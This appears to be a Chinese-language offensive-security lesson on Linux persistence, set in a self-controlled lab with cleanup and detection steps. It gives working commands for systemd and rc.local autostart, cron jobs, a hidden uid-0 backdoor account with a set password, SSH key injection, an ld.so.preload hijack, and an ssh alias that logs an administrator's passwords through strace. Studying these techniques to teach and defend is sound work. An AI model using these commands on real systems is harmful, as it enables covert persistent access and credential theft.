Linux 权限维持
========================================

本节导学
----------------------------------------

学完本节，你能在拿到 root 或普通用户权限后，按"开机、登录、定时、认证、动态链接"五个层各选一种维持手段落地，并在同一页纸上写出它的验证命令与清理命令。前置知识是 ``linux/info`` 的定时任务与自启动枚举、``linux/privilege`` 的 sudo 与 SUID 判据。真实工作中，维持是交付的一部分，也是应急响应里最需要彻底清干净的部分：清不干净等于没处置。

原理
----------------------------------------

维持的本质是"让系统在每次进入某个状态时，自动执行我指定的一条命令"。可用的状态有五种：开机（init 脚本、rc.local、systemd unit）、登录（profile、bashrc）、定时（cron、anacron、systemd timer）、认证（账号、authorized_keys）、动态加载（ld.so.preload、内核模块）。

可以类比成钥匙托管：你不需要每天守在门口，只要把钥匙交给"每天一定会来的人"——值班员（systemd）、定时工（cron）、前台（login shell）。钥匙放得越靠系统底层，越不容易被发现，也越难清理。

因果链与提权同源：都是"某个常驻执行者读取一个可写资源"。区别只在时间方向——提权要"现在变成 root"，维持要"以后还能回来"。所以判断一条维持手段是否可靠，只看三件事：触发条件是否稳定、执行者身份是否够高、资源是否可写且持久。

分类与判断
----------------------------------------

- 按权限层级分：用户级（crontab、``~/.bashrc``、``~/.ssh``）与系统级（``/etc/cron.d``、systemd unit、``rc.local``）。判据是当前身份能否写目标目录。
- 按触发时机分：开机触发、登录触发、定时触发、事件触发。判据是"我希望什么时候回来"，重启型目标选开机，交互型目标选登录。
- 按隐蔽性分：明文脚本、隐藏文件（``.`` 开头）、合法进程代理、动态链接劫持、内核模块。判据是目标环境有没有文件完整性监控。
- 按可清理性分：单行 crontab 最容易删，内核模块最难清。判据是"能否用一条命令完全回滚"，除非有特殊需求，优先选单文件单行形态。

前置知识速查
----------------------------------------

- crontab 格式：``分 时 日 月 周 命令``，``*/5 * * * * /bin/sh -c 'id'`` 表示每五分钟一次。
- systemd 骨架：unit 里 ``ExecStart``、``WantedBy=multi-user.target``，改完必须 ``systemctl daemon-reload``。
- rc.local 前提：文件存在、有可执行权限、首行有 shebang，缺一项就不执行。
- 登录脚本顺序：``/etc/profile`` → ``/etc/profile.d/*.sh`` → ``~/.bash_profile`` → ``~/.bashrc``，非交互 shell 不读 bashrc。
- 动态加载优先级：``/etc/ld.so.preload`` 对所有进程生效，优先级高于 ``LD_PRELOAD`` 环境变量。

环境准备
----------------------------------------

- 靶场：一台 Ubuntu 虚拟机，一个 root 与一个普通用户 ``USER``，备快照用于反复重置。
- 变量：一条固定命令当作"载荷"，本节统一用写文件代替真实回连，便于观察。
- 前提：所有实验都在自己可控的机器上做，清理步骤与落地步骤写在同一个文件里。

::

    export TARGET=TARGET_IP USER=USER PORT=443
    printf '#!/bin/sh\nid > /tmp/.keep_alive\n' > /tmp/.keep.sh && chmod +x /tmp/.keep.sh

分步实操
----------------------------------------

第一步：先摸清权限基础
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

维持的位置由权限决定，先用四条命令判断"我能写哪里"。

::

    id; sudo -l 2>/dev/null
    find / -perm +4000 -ls 2>/dev/null | head
    find / -perm -u=s -type f 2>/dev/null | head
    find / -user root -perm -4000 -print 2>/dev/null | head
    find / -user root -perm -4000 -exec ls -ldb {} \; 2>/dev/null | head

应看到：``sudo -l`` 里若有 ``NOPASSWD`` 程序，你已经有 root 路线，不必再谈用户级维持；``-perm -u=s`` 与 ``-perm -4000`` 等价，``-exec ls -ldb`` 比 ``-ls`` 多给出属主与时间，便于发现近期被改动过的 SUID 文件。判读：能写 ``/etc`` 就做系统级，只能写家目录就做用户级，具体利用形态见 ``linux/privilege``。

第二步：开机自启动
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

::

    echo '/bin/sh /tmp/.keep.sh' >> /etc/rc.d/rc.local && chmod +x /etc/rc.d/rc.local
    cat > /etc/systemd/system/keep.service <<'EOF'
    [Unit]
    Description=keep
    [Service]
    Type=oneshot
    ExecStart=/bin/sh /tmp/.keep.sh
    [Install]
    WantedBy=multi-user.target
    EOF
    systemctl daemon-reload; systemctl enable --now keep.service

应看到：``systemctl status keep.service`` 显示 ``active (exited)``，``ls -l /etc/systemd/system/multi-user.target.wants/`` 出现 ``keep.service`` 链接，说明已挂进开机链。判读：``Type=oneshot`` 适合跑完就退的脚本，常驻进程用 ``simple``；``ExecStart`` 必须绝对路径，写相对路径会报 ``No such file or directory``。``rc.local`` 在新发行版里默认被禁用，要先 ``systemctl enable rc-local``。

第三步：定时任务层
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

::

    (crontab -l 2>/dev/null; echo "*/5 * * * * /bin/sh /tmp/.keep.sh") | crontab -
    echo "*/10 * * * * root /bin/sh /tmp/.keep.sh" > /etc/cron.d/keep && chmod 644 /etc/cron.d/keep
    crontab -l; cat /etc/cron.d/keep
    grep CRON /var/log/syslog 2>/dev/null | tail -5

应看到：``crontab -l`` 回显新增行；``/var/log/syslog`` 里出现 ``(root) CMD (/bin/sh /tmp/.keep.sh)`` 说明真的被调度了。判读：``/etc/cron.d`` 里的文件必须带用户名字段（本例的 ``root``），否则整行被忽略；分钟位写 ``*/5`` 才表示每五分钟，写 ``5`` 是每小时第 5 分钟。

第四步：账号与密钥层
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

::

    useradd -o -u 0 -g 0 -M -s /bin/bash support 2>/dev/null
    echo 'support:P@ssw0rd!' | chpasswd
    mkdir -p /home/USER/.ssh && chmod 700 /home/USER/.ssh
    echo 'ssh-ed25519 AAAA...REPLACE_WITH_REAL_PUBKEY lab@example.com' >> /home/USER/.ssh/authorized_keys
    chmod 600 /home/USER/.ssh/authorized_keys; chown -R USER:USER /home/USER/.ssh

应看到：``grep :0 /etc/passwd`` 多出一行 ``support:x:0:0``，这就是重复 uid 0 的后门账号，``su support`` 直接是 root。``authorized_keys`` 权限不是 600 或属主不对时 sshd 会静默拒绝，日志里是 ``Authentication refused: bad ownership or modes``。判读：账号层最容易被账号审计发现，密钥层最容易长期存活，两者都要记录清理命令。

第五步：登录脚本与动态链接
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

::

    echo '/bin/sh /tmp/.keep.sh' >> ~/.bashrc
    echo '/bin/sh /tmp/.keep.sh' >> /etc/profile.d/keep.sh && chmod +x /etc/profile.d/keep.sh
    echo '/tmp/.evil.so' >> /etc/ld.so.preload
    alias ssh='strace -o /tmp/.ssh.log -e read,write,connect -s 2048 ssh'

应看到：新开一个交互终端后 ``/tmp/.keep_alive`` 时间戳更新，说明登录脚本生效；``alias ssh`` 那条不是维持而是"记录下一位管理员的 SSH 输入"，``-s 2048`` 把单次读写长度放大到 2KB，口令与私钥内容都可能被完整写进 ``/tmp/.ssh.log``。判读：``/etc/ld.so.preload`` 写入不存在的库会让几乎所有命令启动失败，属于高风险手段，测试前必须准备恢复 shell。

第六步：通道级后门与 rootkit 判据
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

::

    ss -antp | grep -E ":(PORT)\b"
    lsmod | grep -iE "hide|rootkit" ; ls -la /tmp | grep "^\..*\." 
    rkhunter --check --sk 2>/dev/null | tail -20
    chkrootkit 2>/dev/null | grep -i infected

应看到：``ss`` 里出现你不认识的监听端口，是端口复用类后门的典型特征；以 ``.`` 开头的隐藏文件在 ``ls`` 默认输出里不可见，``ls -la`` 才看得到。判读：ICMP 与 DNS 隧道类后门在 ``ss`` 里看不到常驻端口，要用 ``tcpdump`` 抓 ``icmp`` 与 ``port 53`` 才能发现；内核模块类 rootkit 会让 ``lsmod`` 与 ``/proc/modules`` 的输出不一致，两者交叉比对才有效。

验证与判读
----------------------------------------

- 成功判据：重启机器、重新登录、等待一个调度周期，三种情况下载荷都执行了一次。
- 失败先查三件事：unit 文件名与 ``enable`` 的对象名是否一致；``systemctl status cron`` 或 ``crond`` 是否在跑；脚本首行 shebang 与可执行权限是否齐全。
- 清理顺序：先断触发（删 unit、删 crontab 行、禁用账号），再删落地文件，最后核对 ``systemctl list-unit-files`` 与 ``crontab -l`` 没有残留。

常见坑
----------------------------------------

- 改了 unit 不生效：现象是行为仍是旧的，原因是没跑 ``systemctl daemon-reload``。
- rc.local 里写了命令但开机没执行：现象是文件无变化，原因是文件没有可执行权限或 rc-local 服务未启用。
- cron 行被忽略：现象是 ``crontab -e`` 保存成功但从不执行，原因是 ``/etc/cron.d`` 文件缺少用户字段或末尾无换行。
- authorized_keys 写了却登不上：现象是仍提示输入口令，原因是 ``.ssh`` 目录或文件权限过宽被 sshd 拒绝。
- 写坏 ``ld.so.preload`` 后所有命令报错：现象是 ``ls`` 都无法执行，原因是预加载的库不存在，需用 ``LD_PRELOAD= /bin/sh`` 或救援模式恢复。

练习
----------------------------------------

1. 分别用 systemd unit 与 ``/etc/cron.d`` 做一次维持，写出各自的验证命令。
2. 建一个重复 uid 0 的账号，用 ``grep :0 /etc/passwd`` 找出它，并写出完整清理步骤。
3. 在 ``/etc/profile.d`` 放一个脚本，解释为什么它能影响所有用户的登录 shell，而非只影响 bash。
4. 用 ``ld.so.preload`` 做一个无害的库劫持，验证后再恢复，记录恢复用到的两种方法。
5. 综合题：给你一台已被维持过的机器，只用 ``systemctl list-unit-files``、``crontab -l``、``find -mtime -3``、``ss -antp`` 四项输出，找出全部后门并排序清理顺序。

小结
----------------------------------------

原理是"让某个常驻执行者在特定状态读到我写的资源"；判据是"触发稳定性 + 执行者身份 + 路径可写性"；动作是选层落地、三向验证、断触发后清落地。留下清理记录，否则维持就变成事故。

参考链接
----------------------------------------

- `MITRE ATT&CK Persistence <https://attack.mitre.org/tactics/TA0003/>`_
- `systemd.timer 手册 <https://www.freedesktop.org/software/systemd/man/systemd.timer.html>`_
- `crontab(5) 手册 <https://man7.org/linux/man-pages/man5/crontab.5.html>`_
- `GTFOBins <https://gtfobins.github.io/>`_